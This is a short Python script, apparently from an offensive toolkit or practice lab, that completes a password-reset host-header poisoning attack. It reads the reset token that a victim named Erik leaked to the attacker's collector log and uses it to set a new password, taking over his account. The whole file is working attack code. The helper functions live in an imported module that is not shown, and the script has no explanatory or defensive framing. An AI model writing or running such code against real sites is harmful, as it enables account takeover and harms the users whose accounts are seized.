#!/usr/bin/python3 -I
# reset-loot.py <mode> <new password>: the reset link Erik's click carried to your collector, used to choose his password.
import os, re, sys; sys.path.insert(0, os.path.dirname(os.path.realpath(__file__)))
from portal_reset import MODES, collected_token, take_over
words = sys.argv[1:]
if len(words) != 2 or words[0] not in MODES or not re.fullmatch(r"[!-~]{1,64}", words[1]):
    sys.exit("usage: reset-loot.py <mode> <new password>")
mode, password = words
token = collected_token("reset-host-poisoning", mode)      # the newest /oob/<mode>/…/reset/choose?token= in the log
print("token %s… → %s" % (token[:8], take_over(mode, token, password, "reset-host-poisoning")))
